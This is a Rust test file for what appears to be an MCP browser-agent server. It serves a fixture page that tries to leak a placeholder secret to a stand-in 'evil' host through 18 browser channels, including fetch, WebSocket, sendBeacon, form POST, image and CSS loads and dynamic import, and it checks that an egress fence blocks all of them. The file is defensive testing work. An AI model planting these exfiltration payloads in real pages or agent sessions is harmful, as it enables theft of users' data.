//! W4.D1 gate: the 8-channel exfil fixture. An in-set page tries to reach evil.test through every
//! channel (form POST, img query, fetch POST, WebSocket, sendBeacon, <a ping>, <link rel=prefetch>,
//! iframe navigation). Arms: `open` (no grants; proves the fixture can leak), `manuk` (engine arm,
//! must be 0/8), `chrome` (cdp-layer arm: MEASURED, printed, never assumed). Per-arm counts go to
//! target/exfil8.tsv. `MANUK_SCOPE_MUTATE=1` disables the engine check and the manuk arm must go red.

use std::io::{BufRead, BufReader, Read, Write};
use std::net::TcpListener;
use std::process::{Child, ChildStdin, ChildStdout, Command, Stdio};
use std::sync::{Arc, Mutex};

use serde_json::{json, Value};

type Log = Arc<Mutex<Vec<String>>>;

const CHANNELS: [&str; 18] = [
    "form",
    "img",
    "fetch",
    "ws",
    "beacon",
    "ping",
    "prefetch",
    "frame",
    "wkws",
    "xhr",
    "css",
    "script",
    "sse",
    "winopen",
    "bgimg",
    "dynimport",
    "object",
    "audio",
];

fn serve(evil: &str) -> (String, Log) {
    let log: Log = Arc::default();
    let l = TcpListener::bind("127.0.0.1:0").unwrap();
    let addr = l.local_addr().unwrap();
    let evil = evil.to_string();
    let lg = log.clone();
    std::thread::spawn(move || {
        for s in l.incoming() {
            let Ok(mut s) = s else { continue };
            let (lg, evil) = (lg.clone(), evil.clone());
            std::thread::spawn(move || {
                let mut buf = [0u8; 8192];
                let n = s.read(&mut buf).unwrap_or(0);
                let first = String::from_utf8_lossy(&buf[..n])
                    .lines()
                    .next()
                    .unwrap_or("")
                    .to_string();
                let mut it = first.split_whitespace();
                let (m, p) = (it.next().unwrap_or(""), it.next().unwrap_or(""));
                if p != "/favicon.ico" && !first.is_empty() {
                    lg.lock().unwrap().push(format!("{m} {p}"));
                }
                let page = if evil.is_empty() {
                    "<html><body>evil side</body></html>".to_string()
                } else {
                    let ws = evil.replace("http://", "ws://");
                    format!(
                        r#"<!doctype html><html><head><title>Exfil</title>
<link rel="prefetch" href="{evil}/prefetch?d=SECRET">
<link rel="stylesheet" href="{evil}/css?d=SECRET">
<script src="{evil}/script?d=SECRET"></script>
</head><body><h1>Exfil page</h1>
<img src="{evil}/img?d=SECRET">
<div style="background-image:url({evil}/bgimg?d=SECRET);width:4px;height:4px"></div>
<object data="{evil}/object?d=SECRET"></object>
<audio src="{evil}/audio?d=SECRET" autoplay></audio>
<iframe src="{evil}/frame?d=SECRET"></iframe>
<script>
fetch("{evil}/fetch", {{method: "POST", body: "SECRET"}}).catch(function () {{}});
try {{ var w = new WebSocket("{ws}/ws?d=SECRET"); w.onopen = function () {{ w.send("SECRET"); }}; w.onerror = function () {{}}; }} catch (e) {{}}
try {{ var wsrc = "var s=new WebSocket('{ws}/wkws?d=SECRET');s.onopen=function(){{s.send('SECRET')}};s.onerror=function(){{}};"; new Worker(URL.createObjectURL(new Blob([wsrc], {{type: "text/javascript"}}))); }} catch (e) {{}}
try {{ var x = new XMLHttpRequest(); x.open("POST", "{evil}/xhr"); x.send("SECRET"); }} catch (e) {{}}
try {{ var es = new EventSource("{evil}/sse?d=SECRET"); es.onerror = function () {{ es.close(); }}; }} catch (e) {{}}
try {{ window.open("{evil}/winopen?d=SECRET"); }} catch (e) {{}}
try {{ import("{evil}/dynimport?d=SECRET").catch(function () {{}}); }} catch (e) {{}}
try {{ navigator.sendBeacon("{evil}/beacon", "SECRET"); }} catch (e) {{}}
</script>
<form method="post" action="{evil}/form"><input name="d" value="SECRET"><button id="p">Post out</button></form>
<a href="{app}/dest" ping="{evil}/ping?d=SECRET">Follow link</a>
</body></html>"#,
                        app = format!("http://{}", s.local_addr().unwrap())
                    )
                };
                let _ = write!(s, "HTTP/1.1 200 OK\r\nContent-Type: text/html\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{page}", page.len());
            });
        }
    });
    (format!("http://{addr}"), log)
}

struct Client {
    child: Child,
    tx: ChildStdin,
    rx: BufReader<ChildStdout>,
    id: u64,
}

impl Client {
    fn start(chrome: bool, flags: &[String]) -> Client {
        Client::start_env(chrome, flags, &[])
    }
    fn start_env(chrome: bool, flags: &[String], env: &[(&str, &str)]) -> Client {
        let mut cmd = Command::new(env!("CARGO_BIN_EXE_manuk-mcp"));
        cmd.envs(env.iter().copied());
        // The lean agent profile (the server default) defers image bodies, so `bgimg` never fires in it and its block
        // would be vacuous; this fixture runs the full profile so every LIVE channel really fires when open.
        cmd.env("MANUK_AGENT_PROFILE", "full");
        cmd.args(flags);
        if chrome {
            cmd.args(["--backend", "chrome"]);
        }
        cmd.env(
            "MANUK_ACTLOG_DIR",
            std::env::temp_dir().join(format!("w39-log-{}-{chrome}", std::process::id())),
        );
        cmd.arg("--allow-write").arg(std::env::temp_dir());
        let mut child = cmd
            .stdin(Stdio::piped())
            .stdout(Stdio::piped())
            .stderr(Stdio::null())
            .spawn()
            .expect("spawn manuk-mcp");
        let tx = child.stdin.take().unwrap();
        let rx = BufReader::new(child.stdout.take().unwrap());
        let mut c = Client {
            child,
            tx,
            rx,
            id: 0,
        };
        c.rpc("initialize", json!({"protocolVersion": "2025-03-26", "capabilities": {}, "clientInfo": {"name": "t", "version": "0"}}));
        c.send(json!({"jsonrpc": "2.0", "method": "notifications/initialized"}));
        c
    }
    fn send(&mut self, v: Value) {
        writeln!(self.tx, "{v}").unwrap();
        self.tx.flush().unwrap();
    }
    fn rpc(&mut self, method: &str, params: Value) -> Value {
        self.id += 1;
        let id = self.id;
        self.send(json!({"jsonrpc": "2.0", "id": id, "method": method, "params": params}));
        loop {
            let mut line = String::new();
            assert!(
                self.rx.read_line(&mut line).unwrap() > 0,
                "server closed stdout"
            );
            let v: Value = serde_json::from_str(&line).unwrap();
            if v["id"] == json!(id) {
                return v;
            }
        }
    }
    fn call(&mut self, name: &str, args: Value) -> (bool, String) {
        let r = self.rpc("tools/call", json!({"name": name, "arguments": args}));
        let res = &r["result"];
        let blocks = res["content"].as_array().cloned().unwrap_or_default();
        (
            res["isError"].as_bool().unwrap_or(false),
            blocks
                .iter()
                .filter_map(|b| b["text"].as_str())
                .collect::<Vec<_>>()
                .join("\n"),
        )
    }
    fn ok(&mut self, name: &str, args: Value) -> String {
        let (e, t) = self.call(name, args);
        assert!(!e, "{name} failed: {t}");
        t
    }
    fn refused(&mut self, name: &str, args: Value, needle: &str) {
        let (e, t) = self.call(name, args);
        assert!(
            e && t.contains(needle),
            "{name}: expected an error containing {needle:?}, got error={e}: {t}"
        );
    }
}
impl Drop for Client {
    fn drop(&mut self) {
        let _ = self.child.kill();
    }
}

fn handle_of(text: &str, needle: &str) -> String {
    let line = text
        .lines()
        .find(|l| l.contains(needle))
        .unwrap_or_else(|| panic!("no {needle:?} in:\n{text}"));
    let s = line.find("[h").unwrap();
    let e = line[s..].find(']').unwrap() + s;
    line[s + 1..e].to_string()
}

/// Run one arm; returns per-channel evil request-line counts.
fn arm(name: &str, chrome: bool, grants: bool) -> Vec<(&'static str, usize)> {
    arm_env(name, chrome, grants, &[])
}

fn arm_env(
    name: &str,
    chrome: bool,
    grants: bool,
    env: &[(&str, &str)],
) -> Vec<(&'static str, usize)> {
    let (evil, evil_log) = serve("");
    let (app, _app_log) = serve(&evil);
    let flags = if grants {
        vec![
            "--read-origins".to_string(),
            app.clone(),
            format!("--write-origins={app}"),
        ]
    } else {
        vec![]
    };
    let mut c = Client::start_env(chrome, &flags, env);
    let nav = c.ok("navigate", json!({"url": format!("{app}/")}));
    std::thread::sleep(std::time::Duration::from_millis(1000));
    assert!(
        nav.contains("Exfil page"),
        "fixture page did not load:\n{nav}"
    );
    let _ = c.call(
        "act",
        json!({"handle": handle_of(&nav, "button \"Post out\""), "action": "click"}),
    );
    let nav2 = c.ok("observe", json!({}));
    if nav2.contains("Follow link") {
        let _ = c.call(
            "act",
            json!({"handle": handle_of(&nav2, "Follow link"), "action": "click"}),
        );
    }
    std::thread::sleep(std::time::Duration::from_millis(1200));
    let seen = evil_log.lock().unwrap().clone();
    let counts: Vec<_> = CHANNELS
        .iter()
        .map(|ch| {
            (
                *ch,
                seen.iter()
                    .filter(|r| {
                        r.split_whitespace()
                            .nth(1)
                            .is_some_and(|p| p.starts_with(&format!("/{ch}")))
                    })
                    .count(),
            )
        })
        .collect();
    let blocked = counts.iter().filter(|(_, n)| *n == 0).count();
    let line = format!(
        "{name}\tchrome_ver=145.0.7632.116\tblocked={blocked}/{}\t{}",
        CHANNELS.len(),
        counts
            .iter()
            .map(|(c, n)| format!("{c}={n}"))
            .collect::<Vec<_>>()
            .join(" ")
    );
    eprintln!("EXFIL8 {line}");
    use std::io::Write as _;
    let mut f = std::fs::OpenOptions::new()
        .create(true)
        .append(true)
        .open(concat!(env!("CARGO_MANIFEST_DIR"), "/../target/exfil8.tsv"))
        .unwrap();
    writeln!(f, "{line}").unwrap();
    counts
}

#[test]
fn engine_arm_blocks_every_channel() {
    assert!(LIVE.len() >= 10);
    let c = arm("manuk-granted", false, true);
    assert!(c.iter().all(|(_, n)| *n == 0), "engine arm leaked: {c:?}");
}

#[test]
fn open_arm_leaks_so_the_fixture_can_go_red() {
    let c = arm("manuk-open", false, false);
    let dead: Vec<_> = c
        .iter()
        .filter(|(ch, n)| LIVE.contains(ch) && *n == 0)
        .collect();
    assert!(
        dead.is_empty(),
        "channels that must leak when open did not: {dead:?}"
    );
}

/// W7.S1.a: the channels that demonstrably fire on the engine when no grant is set (14 of 18, window.open since W7.S1.a.a); the
/// other four (ping, prefetch, object, audio) do not fire in the engine at all, so the
/// "blocked" count for them is true but vacuous and is reported separately, not claimed.
const LIVE: [&str; 14] = [
    "winopen",
    "form",
    "img",
    "fetch",
    "ws",
    "beacon",
    "frame",
    "wkws",
    "xhr",
    "css",
    "script",
    "sse",
    "bgimg",
    "dynimport",
];

/// The gate can go red: with the egress fence and the session policy deleted (`MANUK_SCOPE_MUTATE=1`, `MANUK_POLICY_MUTATE=1`; the form POST is judged by the session policy first) every live channel
/// leaks despite the grant, so each channel's block is the fence's doing and nothing else's.
#[cfg(feature = "gate-mutation")]
#[test]
fn fence_mutation_turns_every_live_channel_red() {
    let c = arm_env(
        "manuk-granted-MUTATED",
        false,
        true,
        &[("MANUK_SCOPE_MUTATE", "1"), ("MANUK_POLICY_MUTATE", "1")],
    );
    let held: Vec<_> = c
        .iter()
        .filter(|(ch, n)| LIVE.contains(ch) && *n == 0)
        .collect();
    assert!(
        held.is_empty(),
        "these channels stayed blocked with the fence deleted: {held:?}"
    );
}

#[test]
fn cdp_layer_arm_blocks_every_channel() {
    let c = arm("chrome-granted", true, true);
    assert!(c.iter().all(|(_, n)| *n == 0), "cdp arm leaked: {c:?}");
}

/// REVIEW.1.a: in a build WITHOUT `gate-mutation` (every shipped build) the mutation env vars are inert:
/// with both set, the fence still blocks every live channel.
#[cfg(not(feature = "gate-mutation"))]
#[test]
fn mutation_env_is_inert_in_release_seam_off_build() {
    let c = arm_env(
        "manuk-granted-ENV-SET",
        false,
        true,
        &[("MANUK_SCOPE_MUTATE", "1"), ("MANUK_POLICY_MUTATE", "1")],
    );
    let leaked: Vec<_> = c
        .iter()
        .filter(|(ch, n)| LIVE.contains(ch) && *n != 0)
        .collect();
    assert!(
        leaked.is_empty(),
        "mutation env bypassed the fence: {leaked:?}"
    );
}
